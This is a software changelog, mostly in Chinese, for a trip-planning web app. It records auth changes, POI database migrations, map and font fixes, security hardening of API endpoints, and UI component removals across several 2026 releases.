- **TripsListPage unit test** — `tests/unit/trips-list-page.test.tsx` 6 tests covering loading / empty / cross-ref / fallback / 兩種失敗模式。

### Changed
- **Cloudflare Access 全拆** — 不再透過 Access policy 保護 `/manage` / `/admin` / `/api/requests` / `/api/my-trips` / `/api/permissions`。`functions/api/_middleware.ts` 重寫：先試 V2 session cookie（HMAC-SHA256 opaque），再試 Bearer token（用 `D1Adapter('AccessToken').find()`）。CF JWT decode + service token check 的死程式碼移除。
- **Scheduler scripts 改 Bearer auth** — `scripts/tp-request-scheduler.sh` / `scripts/tripline-job.sh` / `scripts/tripline-api-server.ts` 從 `CF-Access-Client-Id`/`Secret` headers 換成 `Authorization: Bearer $(node scripts/lib/get-tripline-token.js)`，TS 版用 `authedFetch` wrapper 401 自動 retry 一次。
- **Password hashing iterations** — `src/server/password.ts` PBKDF2 從 600k 降到 100k 以符合 CF Workers Free plan 10ms CPU budget。Self-describing hash format 確保舊 hash 仍可驗證。Workers Paid plan 啟用後可調回 600k。
- **Signup rate limit** — `functions/api/_rate_limit.ts` SIGNUP `maxAttempts: 3 → 10` per hour per IP（dev + NAT 共用 IP 太緊）。
- **DesktopSidebar padding** — `20px 12px → 20px 14px` 對齊 mockup spacing。
- **SignupPage password hint** — `「至少 8 字元」` 從 label-side `<span>` 移到 input `placeholder`，對齊 mockup-signup-v2。
- **CLAUDE.md auth section** — V2 OAuth 改為 sole auth、附上 mock auth 設定（`.dev.vars` / `DEV_MOCK_EMAIL`）+ admin CLI client provisioning 步驟。
- **`backups/` 加 `.gitignore`** — `scripts/dump-d1.js` 產的 daily JSON dump 不再髒 git status。

### Fixed
- **CSRF middleware bypass `/api/oauth/*` + Bearer requests** — 沒 Origin header 的 CLI curl 不再 403。
- **`get-tripline-token.js` 在 launchd 環境** — scripts launched from launchd 不 source `.env.local`，helper 自己 auto-load。
- **`provision-admin-cli-client.js` iter mismatch** — script 用 600k 但 prod 是 100k，driver `verifyPassword` 從 stored hash 讀 iter，500 error 修掉。
- **AuthBrandHero footnote font-size** — `11px → var(--font-size-caption2)`，pr2-tokens.test.ts hardcode 檢查通過。

### Removed
- **CF Access service token check** — `functions/api/_middleware.ts` 的 `decodeJwtPayload` + CF JWT path 全拆。
- **CF Access fallback link from LoginPage** — V2 self-signup 變唯一 primary CTA。

### Test results
- 988/988 unit tests pass
- TypeScript clean
- Cloudflare Pages prod deploy verified（screenshot evidence in `.gstack/deploy-reports/post-pr321-login.png`）

### Deferred (audit close-out)
- Auth pages AppShell wrap — anonymous click sidebar nav 會 redirect-bounce，需先做 disable-while-anon polish
- `/explore` POI grid + 右 pane detail + category palette — defer 到專屬 explore-redesign sprint（P3 ~90min+）
- `/chat`（LLM concierge）+ `/map`（cross-trip global map）— multi-day implementations，P3

## [2.3.0] - 2026-04-25

**Layout Refactor (B Workstream P1-P4) + V2 OAuth Day 0 spike + A11y polish**。SaaS pivot 第一階段：Mindtrip-inspired 3-pane shell + URL-driven sheet state + Explore MVP。Panva oidc-provider 在 CF Pages Functions + nodejs_compat 下能 import + instantiate（GREEN，進 V2-P1）。詳見 `docs/2026-04-25-session-retro.md` + `docs/v2-oauth-spike-result.md`。

### Added
- `src/components/shell/AppShell.tsx` — 3-pane / 2-pane layout primitive (sidebar + main + sheet slots)
- `src/components/shell/DesktopSidebar.tsx` — 5 nav items（聊天 / 行程 / 地圖 / 探索 / 登入）+ user chip
- `src/components/shell/BottomNavBar.tsx` — Mobile sticky bottom nav (4-tab IA)
- `src/components/trip/TripSheet.tsx` + `TripSheetTabs.tsx` — URL-driven sheet (`?sheet=itinerary|ideas|map|chat`) + ARIA tabs pattern + keyboard nav
- `src/lib/trip-url.ts` — Sheet URL helpers + `sheetTabId` / `sheetPanelId` ID conventions
- `src/pages/{Chat,GlobalMap,Explore,Login}Page.tsx` — 4 個新 page (placeholder + real Explore)
- `src/components/shared/Placeholder.tsx` — Reusable empty-state page UI
- `functions/api/poi-search.ts` — Nominatim search proxy + 24h CDN cache
- `functions/api/pois/find-or-create.ts` — POI master upsert
- `functions/api/oauth/spike.ts` — V2 Day 0 spike endpoint (will be rewritten in V2-P1)
- `migrations/0028_saved_pois.sql` + `0029_trip_ideas.sql` — Phase 1 schema
- `docs/v2-oauth-server-plan.md` + `docs/v2-oauth-spike-result.md` — V2 OAuth design (Panva oidc-provider + D1 adapter)
- A11y：`@media (prefers-reduced-motion: reduce)` global override 加到 `css/tokens.css`

### Changed
- `wrangler.toml` — 加 `compatibility_flags = ["nodejs_compat"]`（V2 OAuth）
- `src/entries/main.tsx` — 加 4 個新 routes + `<TripMapRedirect>` (`/trip/:id/map` → `?sheet=map`)
- `src/pages/{Trip,Manage}Page.tsx` — wrap in AppShell

### Fixed
- `scripts/init-local-db.js` TABLES 順序 — pois 必須在 trip_entries 之前（FK from migration 0026），原序讓 trip_entries / trip_pois import 0 rows
- `TripSheet` map tab 高度只佔 1/4 — TripMapRail sticky + `calc(100dvh - nav-h)` 在 sheet 內失效，加 SCOPED_STYLES override 撐滿
- `/manage` 跳 default trip — 移除 `public/_redirects`（rewrite to /index.html 觸發 wrangler canonical-strip 308 to /），改靠 `dist/manage/` directory canonical 308 to `/manage/`

### A11y (B-P6 partial)
- ARIA tabs pattern 完整關聯（id + aria-controls + role=tabpanel + aria-labelledby + hidden vs unmount）
- Keyboard navigation（ArrowLeft/Right/Home/End on tablist + roving tabindex）
- Color contrast WCAG 2.x AA verified（unit test 13 cases，light + dark theme）
- prefers-reduced-motion global override

### Performance baseline (B-P6 task 6.4)
- Total `dist/`: 1.9 MB raw (~600 KB gzipped initial estimate)
- Largest chunks: html2pdf 914K (lazy on PDF export), vendor 219K, OceanMap 168K (lazy), sentry 134K, TripPage 79K (lazy)
- All page-level routes lazy-loaded via `lazyWithRetry`

### Open follow-ups (B-P6 deferred to next sprint)
- axe-core install + run (task 5.1, 5.2)
- Lighthouse CI workflow (task 6.1-6.3)
- Playwright E2E matrix (task 7.x)
- Sentry release tagging + monitoring (task 10.x)
- TripSheet open/close animation transitions (task 3.1-3.3, 需先實作 transition)
- B-P5 Ideas drag-to-itinerary (V2 排程，等 Ideas tab real UI)
- V2-P1 ~ V2-P7 OAuth Server (14 週)

## [2.2.0.0] - 2026-04-24

**POI Unification Phase 3 — DROP legacy spatial columns，POI master 成為 spatial single source of truth**。`trip_entries` 正式移除 `location` / `maps` / `mapcode` / `google_rating` 四欄，entry 的座標、Google Maps URL、mapcode、評分全數由 `JOIN pois ON trip_entries.poi_id = pois.id` 取得。前後端 fallback 程式碼同步清除，Phase 2 過渡期結束。既有行程 100% 已 backfill（74 個 auto + 17 個 collision 手動分離成獨立 POI），資料全數保留。

### Added
- `migrations/0027_drop_entry_location.sql` — `ALTER TABLE trip_entries DROP COLUMN` 四欄（`location` / `maps` / `mapcode` / `google_rating`）。SQLite 3.35+ / D1 支援原生 `DROP COLUMN`，四欄均無 index / trigger / view，DROP 可直接成功。
- `migrations/rollback/0027_drop_entry_location_rollback.sql` — `ADD COLUMN` 恢復 schema。rollback 只還原 schema 不還原資料，必須搭配 0027 前的 backup 才能完整回退。
- `scripts/resolve-poi-collisions.js` — 為 (name, type) 碰撞 entries 建獨立 pois（名稱後綴 `#{entry.id}` 保證唯一），並重掛 `trip_entries.poi_id`。Phase 3 DROP 前 17 / 91 個 collision entries 全數分離成獨立 POI，保留原始座標。

### Changed
- `functions/api/trips/[id]/days/[num].ts` PUT — INSERT `trip_entries` 移除 `maps` / `google_rating` 欄位。
- `functions/api/trips/[id]/days/[num]/entries.ts` POST — INSERT `trip_entries` 移除 `maps` / `mapcode` / `google_rating` / `location`。
- `functions/api/trips/[id]/entries/[eid].ts` PATCH — `ALLOWED_FIELDS` 移除 `maps` / `mapcode` / `google_rating` / `location`。
- `functions/api/trips/[id]/days/_merge.ts` `assembleDay` — 移除 `entry.location` JSON 解析；spatial 欄位全走 `entry.poi` JOIN 結果。
- `functions/api/trips/[id]/audit/[aid]/rollback.ts` — `TABLE_COLUMNS.trip_entries` 同步移除四欄，確保舊 audit 事件 rollback 不會把已 DROP 欄位寫回。
- `src/types/trip.ts` `Entry` — 移除 `location` / `maps` / `mapcode` / `googleRating`；spatial 欄位透過 `Entry.poi` 取得。
- `src/lib/mapDay.ts` `toTimelineEntry` — `RawEntry` 移除 spatial 欄位，只讀 `raw.poi.*`。
- `src/hooks/useMapData.ts` `extractPinsFromDay` — 移除 `entry.location` fallback，spatial 來源只有 `entry.poi`。
- 測試同步 — `tests/unit/use-map-data.test.ts` / `extract-pins-all-days.test.ts` / `map-day.test.js` / `tests/api/days.integration.test.ts` 改用 `entry.poi` 而非 `entry.location`；`tests/api/helpers.ts seedEntry` 改接 `poiId` 而非 `location`。

### Breaking changes
- 任何外部 tooling / script / MCP 手動寫 `trip_entries.location` / `maps` / `mapcode` / `google_rating` 欄位都會失敗（欄位已 DROP）。必須透過 `PUT /days/:num` body（會走 `findOrCreatePoi` 寫入 pois master）或 `POST /entries` + `PUT /api/trips/:id/entries/:eid/poi-id` 設定 POI。

## [2.1.3.1] - 2026-04-24

**hotfix：migrate 腳本加 confidence gate 保護 map pin 精度**。Phase 2 dry-run 跑完發現 17 / 91 個 legacy entries 屬於 `(name, type)` 碰撞（同名但座標 > 300m 差異，多半是大型複合設施如美浜アメリカンビレッジ、イオンモール、Vessel/Super Hotel 內的不同停點）。若直接 `--apply`，POI 只留第一個 entry 的座標，其他 entry 的精準位置就永遠消失。改為 `--apply` 預設只套用 `confidence ≥ 0.8` 的 entries；低 confidence 項目保留 `poi_id = NULL`，讓 Phase 2 fallback 繼續讀 `entry.location`，等人工用 `PUT /api/trips/:id/entries/:eid/poi-id` 重掛。`--force` flag 可覆蓋此守則。

### Changed
- `scripts/migrate-entries-to-pois.js` — `--apply` 路徑加 `applyList = classified.filter(c => c.confidence >= 0.8)`；新增 `--force` flag。跳過數在 terminal 輸出提醒人工處理。

## [2.1.3.0] - 2026-04-24

**POI Unification Phase 2 — API 寫入 + JOIN 讀取 + 遷移腳本**。Timeline entry 從這版起走 POI master：`PUT /days/:num` 與 `POST /entries` 在寫入 `trip_entries` 後 find-or-create 對應 `pois` 列、回填 `trip_entries.poi_id`；`GET /days/:num` 則把 pois master JOIN 進 `entry.poi`，`toTimelineEntry` 與 `extractPinsFromDay` 優先讀 POI（fallback entry override 作為 Phase 2 遷移期保險）。既有行程無感；Phase 3 drop `entry.location / maps / google_rating` 欄位前跑遷移腳本一次把 legacy 資料回填 POI master 即可。

### Added
- `functions/api/_poi.ts` 流程擴充 — `batchFindOrCreatePois` 與 `findOrCreatePoi` 沒改，但 PUT / POST handler 把 entry 本身當成 POI 送進去，預設 `type = 'attraction'`，caller 可傳 `poi_type` 指定 `transport` / `activity`。
- `functions/api/trips/[id]/days/[num].ts` — PUT 產生 entry 後，以 `entryPoiIdx` 對應到 `batchFindOrCreatePois` 回傳的 ID，batch2 前置 `UPDATE trip_entries SET poi_id = ?`。
- `functions/api/trips/[id]/days/[num]/entries.ts` — POST 在 INSERT 前跑 `findOrCreatePoi`，`poi_id` 跟 `trip_entries` 同一筆 INSERT 寫入。
- `functions/api/trips/[id]/entries/[eid].ts` — PATCH `ALLOWED_FIELDS` 納入 `poi_id`，支援 admin 重掛既有 POI。
- `functions/api/trips/[id]/days/_merge.ts` — `fetchPoiMap` 改為可變參數 `(...rowLists)` 同時吃 trip_pois + trip_entries；`assembleDay` timeline 輸出 `entry.poi`（JSON deep-camel 後成 `entry.poi`）。
- `functions/api/trips/[id]/days.ts` — batch 模式 pois 子查詢 UNION 加入 `trip_entries.poi_id`，多天 GET 也帶 entry.poi。
- `src/lib/mapDay.ts` — `RawEntry.poi` 型別 + `toTimelineEntry` 優先讀 `poi.maps / poi.mapcode / poi.googleRating`。
- `src/hooks/useMapData.ts` — `extractPinsFromDay` 優先讀 `entry.poi.lat/lng`；舊 `entry.location` 留作 Phase 2 fallback。
- `src/types/trip.ts` — `Poi.type` 聯合型別新增 `'activity'`；`Entry.poiId` + `Entry.poi` 欄位。
- `scripts/migrate-entries-to-pois.js` — Phase 2 backfill。heuristic 分類 transport / activity / attraction；`--dry-run` 產出 markdown 報告 + uncertain 清單（confidence < 0.8），gate 5%；`--apply` 產 SQL 檔 + `wrangler d1 execute --remote --file`；`--clean-orphans` 順手清被刪 trip 殘留的 pois。
- `scripts/verify-entry-poi-backfill.js` — coverage assertion，有任何 `poi_id IS NULL` 的 entry 就 exit 1 列清單。
- 測試 — `tests/unit/map-day.test.js`（POI JOIN 4 case）、`tests/unit/extract-pins-all-days.test.ts`（POI 座標優先 2 case）、`tests/api/days-num.integration.test.ts`（PUT 寫 poi_id + GET 回 entry.poi JOIN 2 case）。

### Changed
- `.claude/skills/tp-shared/references/poi-spec.md` — 新增 timeline entry POI 段落說明 `poi_type` body 欄位、表格補 attraction / transport / activity 必填欄位。
- `.claude/skills/tp-quality-rules/SKILL.md` — 開頭補 Phase 2 POI Unification 段落，說明 R11 / R12 / R17 的資料來源自 POI master；body shape 本身不變。

### Security / Hardening（adversarial review 抓到）
- `functions/api/trips/[id]/days/[num].ts` + `functions/api/trips/[id]/days/[num]/entries.ts` — `poi_type` 加白名單驗證，非法值在 batch1 執行前就 400；避免 CHECK 失敗在 batch2 半途炸掉整天資料。
- `functions/api/trips/[id]/entries/[eid].ts` — `poi_id` 從 PATCH ALLOWED_FIELDS 拔掉，避免任何編輯者把 entry 指向任意 POI（跨 trip 資料外洩 / FK 違反）。admin 手動重掛走後續獨立 admin endpoint。
- `functions/api/pois/[id].ts` — DELETE `/api/pois/:id` 前新增 `UPDATE trip_entries SET poi_id = NULL WHERE poi_id = ?`，否則任何被 entry 引用的 POI 都會因 FK constraint 刪不掉。
- `functions/api/trips/[id]/audit/[aid]/rollback.ts` — `TABLE_COLUMNS.trip_entries` 加入 `poi_id`，否則任何 PATCH 含 poi_id 的 entry 稽核事件都無法 rollback。
- **新端點** `PUT /api/trips/:id/entries/:eid/poi-id`（`functions/api/trips/[id]/entries/[eid]/poi-id.ts`）— 取代 PATCH /entries 的 poi_id 路徑；驗證 POI 存在 + entry 屬於該 trip 後才重掛；支援 `poi_id: null` 清空；全部動作寫 audit_log。
- `functions/api/trips/[id]/days/[num]/entries.ts` — POST `findOrCreatePoi` 移進 try/catch 統一 error path；`title` 拒絕僅空白字串；INSERT 失敗仍可能留 orphan POI，交由 `migrate-entries-to-pois.js --clean-orphans` 清。
- `scripts/migrate-entries-to-pois.js` — 加 **(name, type) 碰撞偵測**：同 name+type 不同座標（> ~300m 差異）自動降 confidence 到 0.3 進 uncertain 隊列，避免把不同分店的 `麥當勞` / `駐車場` 合成一筆 POI。

### Migration steps（ship 後）
1. `node scripts/migrate-entries-to-pois.js --dry-run --trip all` — 檢查 heuristic 分類、uncertain 不超過 5%
2. 審閱 `.gstack/migration-reports/{ts}-uncertain.md`，把必要 override 以 `PATCH /entries/:eid` 設 `poi_id`
3. `node scripts/migrate-entries-to-pois.js --apply --trip all --clean-orphans` — 實際寫入 prod D1 + 清 orphan POI
4. `node scripts/verify-entry-poi-backfill.js` — 確認 100% coverage 才能進 Phase 3

## [2.1.2.0] - 2026-04-23

**POI Unification Phase 1 — schema prep（dormant）**。`pois.type` CHECK 新增 `activity`，`trip_entries` 加 nullable `poi_id` FK 欄位 + JOIN index。此階段純 schema，無使用者可見變化。Phase 2（API handler 走 find-or-create 把既有 timeline stop 資料回填 POI master）與 Phase 3（DROP 舊 entry.location 欄位）於後續 PR 進行。

規劃文件：`SPEC.md`（3-phase plan + 6 區 skill spec）；rollback SQL：`migrations/rollback/0025*` + `0026*`（附 apply 順序說明）。

### Added
- `migrations/0025_extend_poi_types.sql` — `pois.type` CHECK 納入 `activity`。SQLite 限制下用 **triple-rename swap** pattern 同時 rebuild `pois` / `trip_pois` / `poi_relations`（單 rebuild 會讓 dependent table 的 FK 指向 dropped `pois_old`，production insert 會 `no such table` fail —— pre-landing review 抓到，已修正 commit `1eb694d`）。
- `migrations/0026_trip_entries_poi_id.sql` — `trip_entries` 新增 `poi_id INTEGER REFERENCES pois(id)` nullable FK + `idx_trip_entries_poi_id` index。為 Phase 2 的 find-or-create / JOIN 路徑鋪路。
- `migrations/rollback/0025_*` + `migrations/rollback/0026_*` — 雙向可逆 SQL，附執行前資料完整性 SELECT + 0026 在 0025 之前 rollback 的順序說明。
- `SPEC.md` — POI unification 3-phase 計劃，依 spec-driven-development skill 6 區結構（objective / commands / project structure / code style / testing strategy / boundaries）。

### Infrastructure
- `.claude/settings.json` — 啟用 `agent-skills@addy-agent-skills` plugin（addyosmani/agent-skills marketplace，提供 spec-driven-development / planning / shipping-and-launch 等 engineering-workflow skills）。

## [2.1.1.0] - 2026-04-23

**移除 Tripline 品牌 logo（lego mark + Trip/Line wordmark）** — 所有頁面 header 的 32×32 Ocean 方塊、三線 lego mark（3 條遞減 opacity 橫線 + 3 個 stud dot）、以及右側 `Trip/Line` wordmark 整個拔掉。TripPage（桌機 topbar）/ ManagePage（AI 編輯 header）/ MapPage / StopDetailPage（header + 404 empty state）/ PageNav（shared sticky nav）五處都不再顯示品牌 logo；各頁同步失去「點 logo 回首頁」入口。meta tag、OG image、manifest、AI 聊天品牌名稱此次不動。

### Removed
- **`TriplineLogo` 元件** — 刪除 `src/components/shared/TriplineLogo.tsx`（-75 行）
- **5 處 header 使用位置** — TripPage / ManagePage / MapPage / StopDetailPage（×2）/ PageNav 全數移除 `<TriplineLogo>` 節點
- **CSS 樣式** — `.tripline-logo` / `.tripline-logo-desktop` / `.ocean-brand` wrapper（`.ocean-brand-label` 保留給 TripPage 行程名稱用）
- **Logo-existence 測試 3 檔** — `tripline-logo-link.test.tsx` / `stop-detail-page-logo.test.tsx` / `map-page-logo.test.tsx`

### Changed
- **`PageNav` prop 縮減** — 移除 `isOnline`（原本僅傳給 TriplineLogo），`AdminPage` 同步更新 caller
- **ManagePage / MapPage / StopDetailPage** — 刪除僅用於傳遞 TriplineLogo 的 `isOnline` 本地變數與 import
- **TripPage topbar** — `ocean-brand` wrapper 消失後，`DestinationArt` 與 `.ocean-brand-label`（行程名稱）改為 `.ocean-topbar-left` 的直接 flex sibling
- **反向 assertion 測試** — `stop-detail-topbar-layout.test.tsx`（header 2 children + 不含 home link）、`admin-page.test.tsx`（PageNav 內不含 Tripline home link），防止 logo 意外復活
- **`DESIGN.md`** — Decisions Log 新增 2026-04-23 棄用紀錄；Components / Icons section 移除 lego mark 描述

## [2.1.0.2] - 2026-04-23

**桌機行程地圖改走真實道路曲線** — 桌機右側 sticky map 之前用兩點直線連接各 stop，手機 MapPage 用 Mapbox Directions 畫實際道路。同一趟行程在兩個裝置看到完全不同的路線呈現。這版統一：桌機也走 Mapbox，曲線沿道路繞、與手機視覺一致。

### Fixed
- **桌機 TripMapRail polyline 直線 → 曲線** — TripMapRail 改為 delegate 給 OceanMap（之前是獨立 Leaflet 實作+ `L.polyline` 直線）。桌機 sticky map 現在用 `useRoute` 從 Mapbox Directions 抓實際道路，與手機 MapPage 共用同一渲染引擎、cluster 邏輯、font stack、IndexedDB 路線快取。使用者在兩個裝置看到的地圖線條從此一致。
- **桌機 re-render 不再 wipe 地圖位置** — OceanMap 加 `fitOnce` 旗標。TripPage IIFE 每次 re-render 會重建 pins 陣列，之前會把 rail 強拉回全行程 bounds、蓋掉使用者 drag + scroll-spy pan。現在首次 fitBounds 後保留使用者拖曳位置。
- **Scroll spy pan 位置還原為全 pin 平均** — 上一版 refactor 把 day centroid 從「全 pin 平均」改成「只算 entry pins」，hotel-only 天就不會 pan、含 hotel 的天 pan 位置會偏移。這版改回含 hotel 的全 pin 平均，行為真正與原本一致。

### Changed
- **TripMapRail 精簡為 thin wrapper**（-115 +45 行，淨 -261 連測試）— 移除自有 `useLeafletMap` + `L.marker` + `L.polyline` + `createPinIcon` + 部分 SCOPED_STYLES。保留 sticky layout + IntersectionObserver scroll spy + 點 pin 跳 `/trip/:id/stop/:eid` 的 navigation 邏輯。

## [2.1.0.1] - 2026-04-23

**字體一致性稽核修復** — 跨桌機 + 手機所有頁面字體統一為 Inter。使用者體感：/manage、/admin 的 button chip 不再用 Arial，地圖 pin 標號不再用 Helvetica Neue / system-ui，Leaflet +/− zoom 按鈕不再用 Lucida Console，整個 app 視覺更統一。

### Fixed
- **Tailwind 4 `text-*` utility class 靜默失效** — `@theme` 沒註冊 `--text-*` token，導致 `text-caption` / `text-caption2` / `text-callout` / `text-body` 等 class 不生效；所有寫這些 class 的 button / span 退回瀏覽器 UA default（Windows `button` = Arial 13.33px）。新增 12 個 `--text-*` alias 從 `--font-size-*` 對映，全部 utility class 一次啟用。
- **`<button>` / `<input>` 字體繼承斷裂** — Tailwind 4 的 `@import "tailwindcss/theme"` 不含 preflight reset；新增全域 `button, input, select, textarea { font-family: inherit; font-size: inherit; }` 讓所有 form element 拿到 body 的 Inter。
- **地圖 pin marker 字體錯誤** — `TripMapRail.tsx` `createPinIcon` 的 inline style 硬寫 `font-family: system-ui`；`OceanMap.tsx` `.ocean-map-pin` 用 `font-family: inherit`（從 Leaflet `.leaflet-container` 繼承 Helvetica Neue）。三處都改用 `var(--font-family-system)` token。
- **Leaflet 預設控件字體** — `+` / `−` zoom 按鈕用 Leaflet stylesheet 預設的 Lucida Console；attribution 用 Helvetica Neue。新增 `.ocean-map-container` 與 `.trip-map-rail` scope 內的 `.leaflet-bar a` / `.leaflet-control-attribution` font-family override。

## [2.1.0.0] - 2026-04-23

**MapPage 多天總覽** — 地圖頁 (`/trip/:tripId/map`) 新增「總覽」模式：最左側 tab 切換到 `?day=all` 後，地圖一次顯示全行程所有景點 pin，每天用不同顏色 polyline 連接路線（與桌機側邊 TripMapRail 一致的 10 色 Day palette）。單日模式 polyline 也改用當天顏色，兩個入口視覺語言統一。點卡片可跨天 flyTo 定位，切 tab 秒速且不重抓路線。

### Added
- **MapPage「總覽」tab** — 日期 tabs 最左側新增「總覽」選項，顯示「{N} 天」副標。URL `/trip/:tripId/map?day=all` 進入總覽模式；既有 `?day=N` 行為保留。
- **多天多色 polyline** — 總覽模式下每天 polyline 用 `dayColor(N)` 著色（10 色循環：sky/teal/amber/rose/violet/lime/orange/cyan/fuchsia/emerald -500）。跨天不畫連線，每天路線獨立。
- **單日模式 polyline 改用 dayColor(N)** — 之前固定 accent 色，現在與 TripMapRail 對齊。同一趟 Day 3 在桌機 rail 和 MapPage 都看到 amber-500。
- **Entry card 跨天定位** — 總覽模式下卡片前綴 `D{N}` 著上當天色。點任一天的卡片可直接 flyTo 該景點座標，不自動切 tab（保留多天視野）。
- **`extractPinsFromAllDays(allDays)` util** — 新 export 於 `src/hooks/useMapData.ts`，回傳 `{ pins, pinsByDay: Map<number, MapPin[]>, missingCount }`。TripMapRail 和 MapPage 共用資料結構。
- **OceanMap `pinsByDay` / `dayNum` props** — 共用 Leaflet 元件支援多天多色 polyline；`buildSegments(params)` 抽為 pure helper 供單元測試。
- **11 個新 runtime 測試** — `extract-pins-all-days.test.ts`（5）、`ocean-map-build-segments.test.ts`（6，含 hotel 過濾 + 跨天不連線契約）、`map-page-overview-runtime.test.tsx`（5，含 `?day=all` 下 fitBounds 不 flyTo、tab 切換 URL/props 同步）。另有 5 個 source-level regression guards。
- **DESIGN.md「地圖 chrome 子例外」** — 記錄 Day 指示 tab active state 可用 `dayColor(N)` 著色（其餘 chrome 仍守 Ocean accent）。

### Changed
- **Day tab 觸控目標 ≥ 44px** — `.map-page-day-tab` `min-height` 從 40px 改 `var(--spacing-tap-min, 44px)`（padding 10px/12px → 12px/14px），符合 Apple HIG。
- **OceanMap viewport follow 優化** — `pins.find()` O(n) 換成 `pinIndexById.get()` O(1)（焦點切換時每次省掉一次線性掃描，overview 模式 30+ pins 尤其有感）。
- **Segment React key 穩定化** — per-day key 從 `d${d}:${a.id}->${b.id}` 簡化為 `${a.id}->${b.id}`，切換 overview↔單日 tab 時 Segment 保持 identity，不再整組 remount / 重新 fetch Mapbox 路線。

### Fixed
- **Overview 初始載入被拉到第一站** — `?day=all` 開啟時不再預設 `activeEntryId` 為第一張 card，OceanMap 走 `fitBounds` 顯示全行程而非 `flyTo` 第一站（Codex adversarial + structured review 雙確認的 P1 bug）。
- **Overview 誤畫 hotel→第一站線段** — per-day polyline 過濾 `type === 'entry'`，對齊 TripMapRail 契約（hotel 是夜棲點不參與路線）。
- **Overview 大行程 pins 不 cluster** — `cluster={!isOverview ? false : undefined}` 讓 OceanMap 內建閾值（>10 pins 自動 cluster）在總覽模式生效。

## [2.0.3.0] - 2026-04-23

R19 — 每日首 timeline entry 橋接前日飯店 check-out。使用者體感：Day 2~7 每天都從「前日飯店退房」開始，時間軸連貫不跳段；Day 1 首 entry 為抵達點。同時移除不再需要的「住宿資訊」card 與「每日/全程交通統計」card（資訊已整合至 timeline）。

### Added
- **OpenSpec change `daily-first-stop-hotel-bridge`** — 3 個 spec delta：新增 `daily-first-stop`（定義 Day N timeline[0] 必為 Day N-1 hotel check-out）、修訂 `trip-quality-rules-source`（R19 入列）、移除 `transport-stats-always-open`（card 已刪）。含 proposal.md / design.md / tasks.md。
- **`tp-quality-rules` R19** — 每日首 entry 規則：Day 1 抵達點、Day N≥2 為前日 `day.hotel` check-out entry（title 含「退房」語意、location 同飯店 POI、不複製 hotel.infoBoxes；若 breakfast.included=true 則 description 開頭 inject「🍳 早餐：…」）。與 R0/R8 正交。
- **`tp-rebuild` step 5b**、**`tp-create` step 4 R19 規則**、**`tp-edit` step 7 travel R19 警示** — 所有 data skill 都納入 R19 rebuild / validate / edit 流程。
- **3 個 R19 紅燈測試**：`tests/unit/day-section-no-hotel-driving-card.test.ts`（7 assertions）、`trip-page-no-trip-driving-stats.test.ts`（3）、`trip-export-no-hotel.test.ts`（7）。

### Removed
- **`src/components/trip/Hotel.tsx`**（-81 lines）— 住宿資訊 card 下架。hotel info 由 timeline[0] 的 check-out entry 承載。
- **`src/components/trip/DrivingStats.tsx`**（-193 lines）— 每日交通統計 card + 全行程交通統計 card 下架。交通資訊改以各 entry 的 travel 欄位就地呈現。
- **`src/lib/drivingStats.ts`**（-162 lines）— `calcDrivingStats` / `calcTripDrivingStats` 計算邏輯整包移除。
- **`src/lib/formatUtils.ts`** — 僅剩 `export {}` 空殼（唯一 caller `formatMinutes` 已隨 drivingStats.ts 移除）。
- **`src/lib/mapDay.toHotelData`** + `HotelData` / `RawHotel` / `RawParking` 類型（-95 lines）— toTimelineEntry 取代其資料路徑。
- **`src/lib/constants.ts`**：`DRIVING_WARN_MINUTES` / `DRIVING_WARN_LABEL` / `TRANSPORT_TYPES` / `TRANSPORT_TYPES_ORDER`（-24 lines，僅 DrivingStats 使用）。
- **`TripPage.tsx` tripDrivingStats 計算 + prop 傳遞**（-14 lines）。
- **`TripSheetContent.tsx` `driving` / `prep` / `emergency-group` / `ai-group` 四個 sheet case + ACTION_MENU_GRID `driving` 項**（-45 lines）。
- **`OverflowMenu.tsx` `driving` 選項**、**`MobileBottomNav.tsx` `driving` sheet case**。
- **`tripExport.ts` Markdown 🏨 住宿 / 退房 header + CSV 住宿名 / 退房時間 columns + hotel row**（-49 lines）。
- **E2E `每日交通統計` + `全旅程交通統計` describe blocks**（tests/e2e/trip-page.spec.js -51 lines）。

### Changed
- **`DaySection.tsx`** — 簡化渲染：只保留 Ocean hero card、Weather card、Timeline；Hotel 與 DayDrivingStatsCard 兩個 render block 移除。
- **`map-day.test.js`** — 3 個 `toHotelData` 測試案例改寫為 `toTimelineEntry` restaurants（URL 模式 + name fallback）。
- **`overflow-menu-divider.test.tsx`** — 分隔線位置由 4/5/8 改為 3/5/7（driving item 移除後）。
- **`quick-panel.test.js`** — action-menu item count 從 13 降至 11。

### Process
- **TDD 紅→綠**：commit `e97180d` 先建 3 個紅燈測試，`870018e` 完成 UI 綠階段，`b05a865` 清理死碼。
- **R19 data migration 已於 7 個 trip 驗證**：本 branch 同 session 跑過 `/tp-rebuild okinawa-trip-2026-HuiYun`（D1 直寫，不進 PR diff），產出 7/7 天 R19 合規 timeline。Prod 驗證：Day 2-6 首 entry 為前日飯店 check-out entry。
- **OpenSpec 流程**：propose → apply（本 PR）→ 待 merge 後 archive。
- **Tests**：610 unit + 179 api = **789 tests all green**，無新增 regression。

## [2.0.2.8] - 2026-04-22

PR 11 post-hoc audit 發現的 tech debt 清理。純 refactor + 1 個 silent bug fix（malformed time 格式顯示「NaNm」字串）。使用者體感：當 time 欄位意外格式錯時不再顯示 "NaNm" 垃圾文字。

### Added
- **`src/lib/timelineUtils.ts`** — 抽出 `parseTimeRange` / `formatDuration` / `deriveTypeMeta` / `parseStartMinutes` / `parseEndMinutes` 共用 util。消除 `TimelineEvent.tsx` / `TimelineRail.tsx` / `Timeline.tsx` 三檔 ~80 行重複邏輯。
- **`tests/unit/timelineUtils.test.ts`** — 43 個 assertions 含 edge cases（null / empty / malformed / 跨日 / NaN / Infinity）+ source-match guards（防止本地 function 定義回流）。

### Fixed
- **`formatDuration(NaN)` → `"NaNm"` 顯示 bug**：`/review` 發現 parseTimeRange 遇 malformed time（例 `"10:ab-11:00"`）時 parseInt 回 NaN，duration → NaN，`formatDuration` 計算結果 `"NaNm"` 被 render 到 stop card。加 `Number.isFinite` guard 覆蓋 NaN / Infinity / -Infinity。

### Changed
- **`TimelineRail.tsx` JSDoc** — 移除過時的「mobile-only compact timeline（設計稿 design_mobile.jsx）」描述，改「桌機與手機統一 compact editorial rail（PR 11 / v2.0.2.7 後）」反映實況。
- **`TimelineEvent.tsx` 刪 unused `index` prop** — 介面宣告但 function body 未使用，dead prop 清理。

### Process
